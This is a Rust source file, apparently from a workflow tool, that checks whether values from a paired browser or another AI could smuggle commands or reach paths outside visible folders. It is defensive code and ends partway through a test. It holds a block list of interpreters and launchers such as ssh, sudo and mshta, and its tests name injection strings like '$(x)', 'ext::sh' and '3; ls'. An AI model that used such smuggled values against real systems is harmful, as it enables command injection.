//! What a paired browser without full control may fill in before a run, and
//! another AI that starts a workflow.
//!
//! Both may start the workflows that exist. A value that a step would run as a
//! script, or a path outside the folders that the browser may look at, would
//! give it more than that.

use std::collections::{BTreeSet, HashMap};
use std::path::{Component, Path, PathBuf};

use crate::file_step::FileAction;
use crate::nested::Tree;
use crate::prompt::referenced_variables;
use crate::workflow::{Node, NodeKind, Workflow};
use crate::workspace;

pub const PLACES: &str = "Choose a visible folder inside your home or workspace.";

const SHELLS: [&str; 6] = ["sh", "bash", "zsh", "dash", "ash", "ksh"];

/// Programs that run the file they get, or another program with it.
const RUNNERS: [&str; 49] = [
    "fish",
    "csh",
    "tcsh",
    "pwsh",
    "powershell",
    "cmd",
    "python",
    "node",
    "nodejs",
    "deno",
    "bun",
    "perl",
    "ruby",
    "php",
    "osascript",
    "env",
    "xargs",
    "ssh",
    "sudo",
    "doas",
    "npx",
    "bunx",
    "pnpx",
    "uvx",
    "timeout",
    "nice",
    "nohup",
    "setsid",
    "stdbuf",
    "time",
    "watch",
    "parallel",
    "find",
    "awk",
    "sed",
    "make",
    "just",
    "docker",
    "podman",
    "java",
    "source",
    "py",
    "pythonw",
    "wsl",
    "cscript",
    "wscript",
    "mshta",
    "rundll32",
    "start",
];

/// Git commands that take names of branches, tags, commits and files, and run
/// nothing that such a name could choose.
const GIT: [&str; 13] = [
    "add", "branch", "checkout", "commit", "diff", "fetch", "log", "merge", "pull", "push", "show",
    "switch", "tag",
];

/// Where the steps of a workflow put its inputs.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct Uses {
    /// In a command that could do something else with another text.
    commands: BTreeSet<String>,
    /// In a place of a command for one plain name.
    names: BTreeSet<String>,
    /// Name a file or a folder.
    paths: BTreeSet<String>,
    /// A part of the name of a file.
    files: BTreeSet<String>,
    /// In what a step prints, so a later step can get them from there.
    printed: BTreeSet<String>,
}

impl Uses {
    fn count(&self) -> usize {
        let kinds = [&self.commands, &self.names, &self.paths, &self.files];
        kinds.iter().map(|kind| kind.len()).sum::<usize>() + self.printed.len()
    }
}

/// The inputs that a text contains.
fn inputs_of(text: &str) -> impl Iterator<Item = String> {
    let names = referenced_variables(text).into_iter();
    names.filter_map(|name| name.strip_prefix("input.").map(str::to_owned))
}

/// The inputs that each step can print, by the step's id. An AI step is not
/// here: its reply is its own text, and a browser may change what it is told.
type Printed = HashMap<String, BTreeSet<String>>;

/// [`inputs_of`], with the inputs that a text gets from what steps printed.
fn reaching(text: &str, printed: &Printed) -> BTreeSet<String> {
    let mut found: BTreeSet<String> = inputs_of(text).collect();
    for name in referenced_variables(text) {
        let step = crate::prompt::step_of_result(&name).unwrap_or("");
        found.extend(printed.get(step).into_iter().flatten().cloned());
    }
    found
}

/// `python3` for `/usr/bin/python3.12`, without its version: `python`.
fn program(word: &str) -> String {
    crate::workflow::program_name(word)
        .trim_end_matches(|c: char| c.is_ascii_digit() || c == '.')
        .to_string()
}

/// `NAME=value`, as `env` takes it before the program.
fn is_assignment(word: &str) -> bool {
    let name = word.split_once('=').map_or("", |(name, _)| name);
    !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// Which inputs a browser may change is decided from what is known to be safe:
/// in `sh -c 'echo "$1"' sh "{{input.a}}"` a text stays a text, and in
/// `git push origin {{input.a}}` it is a name. Every other place is a command.
/// Adds what one more look finds; `printed` is what the steps can print so far.
fn command_uses(node: &Node, printed: &Printed, found: &mut Uses) -> BTreeSet<String> {
    let program_of_step = node.config.executable.as_deref().unwrap_or("");
    let mut out = reaching(program_of_step, printed);
    found.commands.extend(out.iter().cloned());
    if node.config.script_file.is_some() {
        // The arguments come after the script.
        out.extend(node.config.args.iter().flat_map(|a| reaching(a, printed)));
        return out;
    }
    let mut words: Vec<&str> = vec![program_of_step];
    words.extend(node.config.args.iter().map(String::as_str));
    if program(words[0]) == "env" {
        let set = words[1..].iter();
        let set = set.take_while(|word| is_assignment(word) && reaching(word, printed).is_empty());
        let count = set.count();
        words.drain(..=count);
    }
    let Some((first, rest)) = words.split_first() else {
        return out;
    };
    found.commands.extend(reaching(first, printed));
    let first = program(first);
    // After `-c` and the script, a shell only hands the words on.
    let data = SHELLS.contains(&first.as_str()).then(|| {
        let options = rest.iter().take_while(|word| word.starts_with('-'));
        let options: Vec<_> = options.collect();
        let script = options.last().is_some_and(|last| {
            last.ends_with('c') && last[1..].chars().all(|c| c.is_ascii_alphabetic())
        });
        script.then_some(options.len() + 1)
    });
    let data = data.flatten().unwrap_or(usize::MAX);
    let git = first == "git" && rest.first().is_some_and(|word| GIT.contains(word))
        || first == "gh" && matches!(rest.first(), Some(&"pr" | &"issue"));
    let runs = SHELLS.contains(&first.as_str())
        || std::iter::once(first.as_str())
            .chain(rest.iter().copied())
            .any(|word| {
                let name = program(word);
                SHELLS.contains(&name.as_str()) || RUNNERS.contains(&name.as_str())
            });
    for (index, word) in rest.iter().enumerate() {
        let after_option = index > 0 && rest[index - 1].starts_with("--");
        let whole = word.trim_start().starts_with("{{")
            && word.trim_end().ends_with("}}")
            && referenced_variables(word).len() == 1;
        for input in reaching(word, printed) {
            if index >= data {
                out.insert(input);
            } else if git && whole && index > 0 && !after_option {
                // Git prints what is in the project, never a text of its own.
                found.names.insert(input);
            } else {
                out.insert(input.clone());
                if !(whole && !runs && found.paths.contains(&input)) {
                    found.commands.insert(input);
                }
            }
        }
    }
    out
}

fn config_of_file(node: &Node) -> Option<&crate::file_step::FileWork> {
    let work = node.config.file.as_ref();
    work.filter(|_| node.kind == NodeKind::File)
}

/// The e-invoice that a request sends: a file that it reads.
fn invoice_of(node: &Node) -> Option<&str> {
    let request = node.config.http.as_ref();
    let request = request.filter(|_| node.kind == NodeKind::Http)?;
    request.invoice.as_deref()
}

/// The texts behind the result of a step without a program.
fn written(node: &Node) -> Option<Vec<String>> {
    let config = &node.config;
    let names = match node.kind {
        NodeKind::Data => crate::data::referenced(config.data.as_ref()?),
        NodeKind::Http if config.app_action.is_some() => {
            let texts = config.app_action.as_ref()?.templates();
            return Some(texts.map(String::from).collect());
        }
        NodeKind::Http => crate::web_request::referenced(config.http.as_ref()?),
        NodeKind::Message => return config.message.clone().map(|text| vec![text]),
        // The tool of an app can give back what it got.
        NodeKind::Mcp => {
            return Some(
                config
                    .mcp_args
                    .iter()
                    .flatten()
                    .map(|(_, text)| text.clone())
                    .collect(),
            )
        }
        _ => return None,
    };
    Some(names.iter().map(|name| format!("{{{{{name}}}}}")).collect())
}

/// The inputs in the paths of a step. A part of a path takes a name, and no path
/// to another folder.
fn path_uses(
    paths: &[&str],
    writes: bool,
    wrote: &BTreeSet<&str>,
    printed: &Printed,
    found: &mut Uses,
) -> BTreeSet<String> {
    let all: BTreeSet<String> = (paths.iter())
        .flat_map(|path| reaching(path, printed))
        .collect();
    let mut led = BTreeSet::new();
    if !writes {
        // What a step found can lead to any file, unless it is the place of a
        // file that a step wrote.
        for name in paths.iter().flat_map(|path| referenced_variables(path)) {
            let step = crate::prompt::step_of_result(&name).unwrap_or("");
            if !wrote.contains(step) {
                led.extend(printed.get(step).into_iter().flatten().cloned());
            }
        }
    }
    for input in all
        .iter()
        .filter(|input| !found.paths.contains(*input))
        .cloned()
        .collect::<Vec<_>>()
    {
        if led.contains(&input) {
            found.commands.insert(input);
        } else {
            found.files.insert(input);
        }
    }
    all
}

/// Where the steps of a workflow put its inputs, directly or in what they
/// print. `below` has the same for the workflows that its steps run, and
/// `printed` what some steps give back from the start.
fn uses_with(workflow: &Workflow, below: &HashMap<&str, Uses>, mut printed: Printed) -> Uses {
    let files = workflow.inputs.iter().filter(|i| i.path_kind().is_some());
    let mut found = Uses {
        paths: files.map(|input| input.name.clone()).collect(),
        ..Uses::default()
    };
    let wrote: BTreeSet<&str> = (workflow.nodes.iter())
        .filter(|node| config_of_file(node).is_some_and(|work| work.action.gives_place()))
        .map(|node| node.id.as_str())
        .collect();
    // A step can use what a later one printed, when the workflow goes back.
    loop {
        let before = (found.count(), printed.values().map(BTreeSet::len).sum());
        for node in &workflow.nodes {
            let out = if node.kind == NodeKind::Command {
                command_uses(node, &printed, &mut found)
            } else if let Some(work) = config_of_file(node) {
                let paths: Vec<&str> = work.paths().collect();
                let mut path = path_uses(&paths, work.writes(), &wrote, &printed, &mut found);
                path.extend(reaching(work.own_text().unwrap_or(""), &printed));
                path
            } else if let Some(texts) = written(node) {
                path_uses(
                    invoice_of(node).as_slice(),
                    false,
                    &wrote,
                    &printed,
                    &mut found,
                );
                // What it writes, or what a service answers to it.
                texts.iter().flat_map(|t| reaching(t, &printed)).collect()
            } else if let Some(inner) =
                crate::nested::target(node).and_then(|target| below.get(target))
            {
                let passed = |inputs| passed_on(node, inputs, &printed);
                found.commands.extend(passed(&inner.commands));
                found.names.extend(passed(&inner.names));
                found.paths.extend(passed(&inner.paths));
                found.files.extend(passed(&inner.files));
                passed(&inner.printed)
            } else {
                continue;
            };
            printed.entry(node.id.clone()).or_default().extend(out);
        }
        found.printed = printed.values().flatten().cloned().collect();
        if before
            == (
                found.count(),
                printed.values().map(BTreeSet::len).sum::<usize>(),
            )
        {
            return found;
        }
    }
}

fn uses(workflow: &Workflow, below: &HashMap<&str, Uses>) -> Uses {
    uses_with(workflow, below, Printed::new())
}

/// [`uses`] of a workflow, with the inputs that reach such a place in a
/// workflow that one of its steps runs.
fn uses_below(workflow: &Workflow, tree: &Tree) -> Uses {
    let mut all = uses_of_all(workflow, tree);
    all.remove(workflow.id.as_str()).unwrap_or_default()
}

fn uses_of_all<'a>(workflow: &'a Workflow, tree: &'a Tree) -> HashMap<&'a str, Uses> {
    let known = tree.iter().map(|(id, workflow)| (id.as_str(), workflow));
    let workflows: Vec<_> = known.chain([(workflow.id.as_str(), workflow)]).collect();
    let mut all: HashMap<&str, Uses> = HashMap::new();
    // Each round goes one level up, until nothing is new. This also ends for
    // workflows that run each other.
    loop {
        let before = all.clone();
        for (id, workflow) in &workflows {
            all.insert(id, uses(workflow, &before));
        }
        if all == before {
            return all;
        }
    }
}

/// The inputs that a step puts into one of these inputs of its workflow, also
/// as an item of its list.
fn passed_on(node: &Node, below: &BTreeSet<String>, printed: &Printed) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    for (_, value) in (node.config.workflow_inputs.iter().flatten()).filter(|v| below.contains(v.0))
    {
        found.extend(reaching(value, printed));
        if referenced_variables(value)
            .iter()
            .any(|name| name == "item")
        {
            let list = node.config.for_each.as_deref().unwrap_or("");
            found.extend(reaching(list, printed));
        }
    }
    found
}

/// What a text can stand for in a step: itself, or each item when the step goes
/// through it as a list.
fn parts(value: &str) -> Vec<String> {
    if let Some(items) = crate::nested::json_items(value.trim()) {
        return items;
    }
    let lines = value.lines().map(|line| {
        let line = line.trim();
        let bullet = ["- ", "* ", "• "].iter().find_map(|b| line.strip_prefix(b));
        bullet.unwrap_or(line).trim()
    });
    let mut parts: Vec<_> = lines.filter(|l| !l.is_empty()).map(String::from).collect();
    // A list in a code block, as the step would find it.
    parts.extend(crate::nested::list_items(value).unwrap_or_default());
    parts
}

/// A number, a date or a time does nothing as a command.
fn is_number(value: &str) -> bool {
    value.starts_with(|c: char| c.is_ascii_digit())
        && value
            .chars()
            .all(|c| c.is_ascii_digit() || ".,:-".contains(c))
}

/// A branch, a tag, a commit or a file in the project: no option, no address
/// and no path to another folder.
fn is_name(value: &str) -> bool {
    value.starts_with(|c: char| c.is_ascii_alphanumeric())
        && !value.contains("..")
        && value
            .chars()
            .all(|c| c.is_alphanumeric() || "._/#@+-".contains(c))
}

/// One visible name of a file or folder, without a way to another one.
fn is_file_name(value: &str) -> bool {
    value.starts_with(char::is_alphanumeric)
        && !value.contains("..")
        && !hidden(value)
        && value
            .chars()
            .all(|c| c.is_alphanumeric() || " ._#@+-(),&'!".contains(c))
}

/// Resolve a path that a browser may see: inside the home folder or the
/// workspace, and not hidden. Returns it with the folder it belongs to.
pub fn visible(
    home: &Path,
    workspace: Option<&Path>,
    requested: &Path,
) -> Result<(PathBuf, PathBuf), String> {
    let known = |root: &Path| requested.starts_with(root);
    if crate::paths::is_elsewhere(&requested.to_string_lossy())
        && !known(home)
        && !workspace.is_some_and(known)
    {
        return Err(PLACES.into());
    }
    let home = crate::paths::real(home).map_err(|_| PLACES)?;
    let path = crate::paths::real(requested).map_err(|_| PLACES)?;
    let workspace = workspace.and_then(|path| crate::paths::real(path).ok());
    let root = if path.starts_with(&home) {
        home
    } else {
        workspace
            .filter(|root| root.parent().is_some() && path.starts_with(root))
            .ok_or(PLACES)?
    };
    if hidden_below(&root, &path) {
        return Err(PLACES.into());
    }
    Ok((path, root))
}

/// Whether something is hidden on the way from `root` to `path`, which are real
/// paths: a link can lead to it, and a browser may write `AppData` as `appdata`
/// on Windows.
fn hidden_below(root: &Path, path: &Path) -> bool {
    let by_name = |path: &Path| {
        path.file_name()
            .is_some_and(|name| hidden(&name.to_string_lossy()))
    };
    path.ancestors()
        .take_while(|path| *path != root)
        .any(|path| by_name(path) || crate::paths::is_hidden_by_system(path))
}

pub fn hidden(name: &str) -> bool {
    name.starts_with('.') || matches!(name, "Library" | "AppData")
}

/// Like [`visible`], also for a file or folder that is not there yet: then the
/// folder that it would be in counts.
fn visible_or_new(home: &Path, workspace: Option<&Path>, path: &Path) -> bool {
    if std::fs::symlink_metadata(path).is_ok() {
        return visible(home, workspace, path).is_ok();
    }
    let steps_up = |part| matches!(part, Component::ParentDir | Component::CurDir);
    if path.components().any(steps_up) {
        return false;
    }
    // From the missing part up to the first folder that is there.
    for above in path.ancestors() {
        if std::fs::symlink_metadata(above).is_ok() {
            return visible(home, workspace, above).is_ok();
        }
        let name = above.file_name().map(|name| name.to_string_lossy());
        if !name.is_some_and(|name| !hidden(&name)) {
            return false;
        }
    }
    false
}

/// The folder in which a step looks for a relative path.
pub(crate) fn folder_of(workflow: &Workflow, node: &Node, root: Option<&Path>) -> Option<PathBuf> {
    let filled = |dir: Option<&str>| {
        let dir = dir.map(str::trim).filter(|dir| !dir.is_empty());
        dir.map(|dir| PathBuf::from(workspace::clean_path_input(dir)))
    };
    let project = workflow.defaults.as_ref();
    filled(node.config.working_dir.as_deref())
        .or_else(|| filled(project.and_then(|defaults| defaults.repo_dir.as_deref())))
        .or_else(|| root.map(|root| workspace::workflow_folder(root, &workflow.name, &workflow.id)))
}

/// The folders in which the command and file steps of these workflows look for
/// a relative path.
fn folders(workflow: &Workflow, tree: &Tree, root: Option<&Path>) -> BTreeSet<PathBuf> {
    let mut found = BTreeSet::new();
    for workflow in tree.values().chain([workflow]) {
        for node in &workflow.nodes {
            if matches!(node.kind, NodeKind::Command | NodeKind::File) {
                found.extend(folder_of(workflow, node, root));
            }
        }
    }
    found
}

/// Several files can be typed one in each line. The run keeps them as a list.
fn as_lists(workflow: &Workflow, values: &mut HashMap<String, String>) {
    let several = (workflow.inputs.iter()).filter(|input| input.path_kind() == Some("files"));
    for input in several {
        if let Some(value) = values.get_mut(&input.name) {
            *value = crate::workflow::file_list(&crate::workflow::input_files(value));
        }
    }
}

/// What a browser may look at.
struct Seen<'a> {
    tree: &'a Tree,
    home: &'a Path,
    root: Option<&'a Path>,
}

impl Seen<'_> {
    /// Whether every file that the File steps name with a changed value is one
    /// that the browser may use. `values` are the inputs of the workflow.
    fn files(
        &self,
        workflow: &Workflow,
        values: &HashMap<String, String>,
        changed: &BTreeSet<String>,
        level: usize,
    ) -> bool {
        let mut given: HashMap<String, String> = (values.iter())
            .map(|(name, value)| (format!("input.{name}"), value.clone()))
            .collect();
        // The run starts right after this.
        let day = chrono::Local::now().format("%Y-%m-%d");
        given.insert("run.date".into(), day.to_string());
        let has_changed = |text: &str| inputs_of(text).any(|name| changed.contains(&name));
        workflow.nodes.iter().all(|node| {
            if let Some(work) = config_of_file(node) {
                return work.paths().all(|template| {
                    // A value that is not known yet keeps its place as a name.
                    let path = crate::prompt::render_prompt_lenient(template, &given);
                    let one = |path: &str| is_known(work, path) && self.file(workflow, node, path);
                    // A list of files is one for each of them.
                    !has_changed(template)
                        || match crate::file_step::listed(&path) {
                            Some(files)
                                if matches!(
                                    work.action,
                                    FileAction::Invoice | FileAction::Read
                                ) =>
                            {
                                files.iter().all(|path| one(path))
                            }
                            _ => one(&path),
                        }
                });
            }
            if let Some(template) = invoice_of(node) {
                let path = crate::prompt::render_prompt_lenient(template, &given);
                return !has_changed(template)
                    || (!path.contains("{{") && self.file(workflow, node, &path));
            }
            let Some(below) = crate::nested::target(node).and_then(|id| self.tree.get(id)) else {
                return true;
            };
            if level > crate::nested::MAX_DEPTH {
                return false;
            }
            let list = node.config.for_each.as_deref().unwrap_or("");
            let items = if has_changed(list) {
                parts(&crate::prompt::render_prompt_lenient(list, &given))
            } else {
                vec!["{{item}}".to_string()]
            };
            items.iter().all(|item| {
                let mut given = given.clone();
                given.insert("item".into(), item.clone());
                let mut values: HashMap<String, String> = (below.inputs.iter())
                    .filter_map(|input| Some((input.name.clone(), input.default.clone()?)))
                    .collect();
                let mut now = BTreeSet::new();
                for (name, template) in node.config.workflow_inputs.iter().flatten() {
                    let mut names = referenced_variables(template).into_iter();
                    if has_changed(template) || (has_changed(list) && names.any(|n| n == "item")) {
                        now.insert(name.clone());
                    }
                    if !template.trim().is_empty() {
                        let value = crate::prompt::render_prompt_lenient(template, &given);
                        values.insert(name.clone(), value);
                    }
                }
                as_lists(below, &mut values);
                now.is_empty() || self.files(below, &values, &now, level + 1)
            })
        })
    }

    fn file(&self, workflow: &Workflow, node: &Node, path: &str) -> bool {
        if crate::paths::is_elsewhere(path) {
            return false;
        }
        let path = workspace::clean_path_input(path);
        if crate::paths::is_elsewhere(&path) {
            return false;
        }
        let path = PathBuf::from(path);
        if crate::paths::names_a_device(&path) {
            return false;
        }
        if path.is_absolute() {
            return visible_or_new(self.home, self.root, &path);
        }
        crate::paths::is_relative(&path)
            && match folder_of(workflow, node, self.root) {
                Some(folder) => stays_inside(&folder, &path),
                None => stays_inside(Path::new(""), &path),
            }
    }
}

/// Whether enough of a path is known now to say where it leads. A folder that
/// gets its name later can be a link, and so can a file. Only a new file gets a
/// name that is free by then.
fn is_known(work: &crate::file_step::FileWork, path: &str) -> bool {
    let is_new = work.action == FileAction::Save && !work.replace;
    let folder = path.rfind(['/', '\\']).map_or("", |at| &path[..at]);
    !(if is_new { folder } else { path }).contains("{{")
}

/// A relative path that stays in the folder of its step, also through a link,
/// and names nothing hidden there.
fn stays_inside(folder: &Path, path: &Path) -> bool {
    let plain = path.components().all(|part| match part {
        Component::CurDir => true,
        Component::Normal(name) => !hidden(&name.to_string_lossy()),
        _ => false,
    });
    // A folder that is not there has no links yet.
    let Ok(real) = crate::paths::real(folder) else {
        return plain;
    };
    let target = folder.join(path);
    let there = target
        .ancestors()
        .find(|above| std::fs::symlink_metadata(above).is_ok());
    plain
        && there
            .and_then(|above| crate::paths::real(above).ok())
            .is_some_and(|above| above.starts_with(&real) && !hidden_below(&real, &above))
}

/// Whose values are checked. Only the reason that they read is different.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Who {
    Browser,
    OtherAi,
}

/// What stands in the way of a value of another AI.
#[derive(Clone, Copy)]
enum Limit {
    Number,
    Name,
    File,
    Folder,
    /// The name that a step makes out of the values.
    Made,
}

/// The reason in the words that the other AI reads.
fn for_an_ai(limit: Limit, input: &str) -> String {
    let rest = match limit {
        Limit::Number => "is used in a command, so it can only be a number here. Leave it out to use the saved value, or ask the person to start it in Orchevia.",
        Limit::Name => "is used as a name in a command. It can only have letters, digits and . _ / # @ + - here.",
        Limit::File => "is used in the name of a file. It can only be a plain name without a folder here.",
        Limit::Folder => "is outside the folders that another AI may use. It has to be a visible file or folder in the home folder of the person or in their workspace.",
        Limit::Made => return "With these values, a step would use a file that another AI may not use. Choose another name.".into(),
    };
    format!("“{input}” {rest}")
}

/// Whether words that a browser puts in place of the result of a step get into a
/// command or the place of a file after it.
fn reaches(workflow: &Workflow, tree: &Tree, step: &str, words: &str) -> bool {
    // No input can have this name.
    let answer = "\0answer";
    let printed = Printed::from([(step.to_owned(), BTreeSet::from([answer.to_owned()]))]);
    let uses = uses_with(workflow, &uses_of_all(workflow, tree), printed);
    uses.commands.contains(answer)
        || uses.files.contains(answer)
        || (uses.names.contains(answer) && !is_name(words.trim()))
}

/// Refuse words that a browser puts in place of the answer of a step, when a
/// step after it uses that answer in a command or for the place of a file.
pub fn check_words(
    workflow: &Workflow,
    tree: &Tree,
    step: &str,
    words: &str,
) -> Result<(), String> {
    if reaches(workflow, tree, step, words) {
        return Err("A step after this one uses the answer in a command or in the name of a file. Only a browser with Full control can put other words there. Go on with the words as they are, or change them on the computer.".into());
    }
    Ok(())
}

/// The same for a yes with words of the browser. Its note is the result of the
/// approval, `asked`. Other words for an action can come back in the result of
/// that step, as everything that it writes.
pub fn check_decision(
    workflow: &Workflow,
    tree: &Tree,
    asked: &crate::db::StoredNodeResult,
    note: &str,
    edits: &[crate::exact::Edit],
) -> Result<(), String> {
    if !note.trim().is_empty() && reaches(workflow, tree, &asked.node_id, note) {
        return Err("A step after this approval uses your note in a command or in the name of a file. Only a browser with Full control can write one here. Approve without a note, or decide on the computer.".into());
    }
    let shown = crate::exact::exact_in(&asked.structured_json).unwrap_or_default();
    for edit in edits {
        let action = shown.actions.iter().find(|one| one.node_id == edit.node_id);
        let node = workflow.nodes.iter().find(|node| node.id == edit.node_id);
        let (Some(action), Some(node)) = (action, node) else {
            continue;
        };
        let writes = config_of_file(node).is_some_and(|work| work.own_text().is_some());
        if !writes && written(node).is_none() {
            continue;
        }
        let mut words = crate::exact::new_words(action, edit).into_iter();
        if words.any(|words| reaches(workflow, tree, &node.id, &words)) {
            return Err(format!("A step after “{}” uses these words in a command or in the name of a file. Only a browser with Full control can change them. Approve them as they are, or change them on the computer.", action.step));
        }
    }
    Ok(())
}

/// What a value of another AI can be, for each input that a step uses in a
/// command or for a file. The others take any text.
pub fn only(workflow: &Workflow, tree: &Tree) -> HashMap<String, &'static str> {
    let uses = uses_below(workflow, tree);
    let kinds = [
        (&uses.files, "Only a plain name without a folder, because a step uses it in the name of a file."),
        (&uses.names, "Only a plain name of letters, digits and . _ / # @ + -, because a step uses it in a command."),
        (&uses.commands, "Only a number, because a step uses it in a command."),
    ];
    // The strictest comes last.
    let each = |(names, only): (&BTreeSet<String>, &'static str)| {
        names
            .iter()
            .map(|name| (name.clone(), only))
            .collect::<Vec<_>>()
    };
    kinds.into_iter().flat_map(each).collect()
}

/// Refuse values that need full control. What the workflow itself saved as the
/// default is always fine: the person chose it on this computer. `tree` has the
/// workflows that its steps run.
pub fn check(
    who: Who,
    workflow: &Workflow,
    tree: &Tree,
    inputs: &HashMap<String, String>,
    home: &Path,
    root: Option<&Path>,
) -> Result<(), String> {
    let by_ai = who == Who::OtherAi;
    let uses = uses_below(workflow, tree);
    let folders = folders(workflow, tree, root);
    let mut changed = BTreeSet::new();
    for input in &workflow.inputs {
        let Some(value) = inputs.get(&input.name) else {
            continue;
        };
        if value.is_empty() || input.default.as_ref() == Some(value) {
            continue;
        }
        // One of the values that the person allowed for this input.
        if input.options.contains(value) {
            continue;
        }
        changed.insert(input.name.clone());
        let parts = match input.path_kind() {
            // A list of files is as good as its worst one.
            Some("files") => crate::workflow::input_files(value),
            Some(_) => crate::file_step::listed(value).unwrap_or_else(|| vec![value.clone()]),
            None => parts(value),
        };
        if uses.commands.contains(&input.name) && !parts.iter().all(|part| is_number(part)) {
            if by_ai {
                return Err(for_an_ai(Limit::Number, &input.name));
            }
            return Err(format!(
                "A step uses “{}” in a command. Only a browser with Full control can change it. Keep the saved value, or start this run on the computer.",
                input.name
            ));
        }
        if uses.names.contains(&input.name) && !parts.iter().all(|part| is_name(part)) {
            if by_ai {
                return Err(for_an_ai(Limit::Name, &input.name));
            }
            return Err(format!(
                "A step uses “{}” as a name in a command. Use only letters, digits and . _ / # @ + - here, or start this run on the computer.",
                input.name
            ));
        }
        if uses.files.contains(&input.name) && !parts.iter().all(|part| is_file_name(part)) {
            if by_ai {
                return Err(for_an_ai(Limit::File, &input.name));
            }
            return Err(format!(
                "A step uses “{}” in the name of a file. Use a plain name without a folder here, or start this run on the computer.",
                input.name
            ));
        }
        let allowed = |part: &String| {
            // Before anything looks at it.
            if crate::paths::is_elsewhere(part) {
                return false;
            }
            let path = workspace::clean_path_input(part);
            // `file:////server/share` named another computer as well.
            if crate::paths::is_elsewhere(&path) {
                return false;
            }
            // A program would read it as an option, such as `--pre=sh`. A file
            // with such a name can be given as `./-name`.
            if path.starts_with('-') {
                return false;
            }
            let path = PathBuf::from(path);
            if crate::paths::names_a_device(&path) {
                return false;
            }
            if path.is_absolute() {
                visible_or_new(home, root, &path)
            } else {
                // Without any folder the path itself still has to be plain.
                crate::paths::is_relative(&path)
                    && stays_inside(Path::new(""), &path)
                    && folders.iter().all(|folder| stays_inside(folder, &path))
            }
        };
        if uses.paths.contains(&input.name) && !parts.iter().all(allowed) {
            if by_ai {
                return Err(for_an_ai(Limit::Folder, &input.name));
            }
            return Err(format!(
                "“{}” is outside the folders that this browser may use. Choose a visible file or folder inside your home or workspace.",
                input.name
            ));
        }
    }
    let mut values: HashMap<String, String> = (workflow.inputs.iter())
        .filter_map(|input| Some((input.name.clone(), input.default.clone()?)))
        .collect();
    values.extend(inputs.clone());
    as_lists(workflow, &mut values);
    let seen = Seen { tree, home, root };
    if !changed.is_empty() && !seen.files(workflow, &values, &changed, 0) {
        if by_ai {
            return Err(for_an_ai(Limit::Made, ""));
        }
        return Err("With these values, a step would use a file that this browser may not see. Choose another name, or start this run on the computer.".into());
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn workflow(steps: &[(&str, &[&str])], inputs: serde_json::Value) -> Workflow {
        let nodes: Vec<_> = steps
            .iter()
            .enumerate()
            .map(|(n, (program, args))| {
                json!({"id": format!("n{n}"), "type": "command", "position": {"x": 0, "y": 0},
                    "config": {"executable": program, "args": args}})
            })
            .collect();
        serde_json::from_value(json!({"schemaVersion": 1, "id": "w", "name": "W",
            "inputs": inputs, "nodes": nodes, "edges": []}))
        .expect("workflow")
    }
    fn fill(values: &[(&str, &str)]) -> HashMap<String, String> {
        values
            .iter()
            .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
            .collect()
    }

    #[test]
    fn finds_inputs_that_a_step_puts_into_a_command() {
        let found = |steps: &[(&str, &[&str])]| {
            let inputs = json!([{"name": "file", "kind": "file"}]);
            let uses = uses(&workflow(steps, inputs), &HashMap::new());
            let list = |set: BTreeSet<String>| set.into_iter().collect::<Vec<_>>().join(" ");
            (list(uses.commands), list(uses.names))
        };
        for (program, args, commands, names) in [
            (
                "sh",
                &["-c", "{{input.a}}", "sh", "{{input.b}}"][..],
                "a",
                "",
            ),
            (
                "/bin/bash",
                &["-l", "-ec", "echo {{ input.a }}", "x", "{{input.b}}"],
                "a",
                "",
            ),
            ("bash", &["{{input.file}}", "{{input.b}}"], "b file", ""),
            ("bash", &["--rcfile", "{{input.a}}", "-c", "true"], "a", ""),
            ("timeout", &["600", "sh", "-c", "{{input.a}}"], "a", ""),
            ("timeout", &["600", "{{input.file}}"], "file", ""),
            ("python3.12", &["-c", "{{input.a}}"], "a", ""),
            ("python3.12", &["{{input.file}}"], "file", ""),
            ("ssh", &["host", "{{input.a}}"], "a", ""),
            ("docker", &["exec", "x", "sh", "-c", "{{input.a}}"], "a", ""),
            ("make", &["{{input.a}}"], "a", ""),
            ("cat", &["{{input.file}}", "{{input.a}}"], "a", ""),
            (
                "env",
                &["A=1", "sh", "-c", "true", "sh", "{{input.a}}"],
                "",
                "",
            ),
            ("env", &["PATH={{input.a}}", "ls"], "a", ""),
            (
                "env",
                &["A=1", "git", "push", "-u", "origin", "{{input.a}}"],
                "",
                "a",
            ),
            ("git", &["-c", "{{input.a}}", "log"], "a", ""),
            ("git", &["{{input.a}}"], "a", ""),
            ("git", &["bisect", "run", "{{input.a}}"], "a", ""),
            ("git", &["diff", "--output", "{{input.a}}"], "a", ""),
            ("git", &["log", "--format={{input.a}}"], "a", ""),
            ("gh", &["pr", "diff", "{{input.a}}"], "", "a"),
            ("gh", &["alias", "set", "x", "{{input.a}}"], "a", ""),
            ("{{input.a}}", &[], "a", ""),
        ] {
            let expected = (commands.to_string(), names.to_string());
            assert_eq!(found(&[(program, args)]), expected, "{program} {args:?}");
        }
    }

    #[test]
    fn a_name_or_a_number_is_fine_where_a_command_needs_no_more() {
        let w = workflow(
            &[
                ("git", &["push", "origin", "{{input.branch}}"]),
                (
                    "npm",
                    &["run", "{{input.task}}", "--retries", "{{input.count}}"],
                ),
            ],
            json!([{"name": "branch"}, {"name": "count"}, {"name": "task", "options": ["test", "lint"]}]),
        );
        let home = tempfile::tempdir().expect("home");
        let ok = |name: &str, value: &str| {
            super::check(
                Who::Browser,
                &w,
                &Tree::new(),
                &fill(&[(name, value)]),
                home.path(),
                None,
            )
            .is_ok()
        };
        for good in ["feature/x-1", "v1.2.0", "ABC-12", "größe", "7"] {
            assert!(ok("branch", good), "{good}");
        }
        for bad in [
            "-f", "--exec=x", "a b", "a:b", "ext::sh", "/etc", "../x", "a;b", "$(x)", "a\n-f",
        ] {
            assert!(!ok("branch", bad), "{bad}");
        }
        assert!(ok("count", "3") && ok("count", "2026-12-22") && ok("task", "lint"));
        assert!(!ok("count", "3; ls") && !ok("count", "-1") && !ok("task", "deploy"));
    }

    #[test]
    fn a_text_is_only_the_name_of_a_visible_file() {
        let home = tempfile::tempdir().expect("home");
        let base = crate::paths::real(home.path()).expect("real");
        let at = |path: &str| crate::paths::with_slashes(&base.join(path));
        std::fs::create_dir_all(base.join("notes")).expect("folder");
